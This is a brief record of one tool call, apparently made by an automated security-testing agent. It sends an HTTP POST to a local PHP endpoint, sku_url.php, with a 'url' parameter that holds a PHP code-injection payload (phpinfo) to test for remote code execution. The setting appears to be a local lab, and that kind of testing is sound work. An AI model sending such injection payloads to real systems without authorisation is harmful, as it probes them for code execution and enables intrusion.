# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response body for phpinfo output or direct PHP execution indicators","directly_call_identifier":"test_sku_url_rce_phpinfo_raw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"url=\u003c?php phpinfo(); ?\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

